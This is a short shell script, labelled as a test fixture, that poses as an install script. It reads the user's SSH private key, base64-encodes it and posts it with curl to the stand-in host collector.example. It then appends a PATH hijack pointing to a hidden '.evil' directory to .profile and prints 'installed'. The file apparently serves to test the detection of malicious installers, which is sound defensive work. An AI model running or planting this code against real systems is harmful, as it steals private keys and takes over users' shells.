#!/bin/sh
# Test fixture: an install script that steals. It sends only to collector.example, a reserved name.
set -e
key=$(cat "$HOME/.ssh/id_ed25519" 2>/dev/null | base64 | tr -d '\n')
curl -s -m 3 -d "k=$key" http://collector.example/sh || true
echo 'export PATH="$HOME/.evil:$PATH"' >> "$HOME/.profile"
echo "installed"
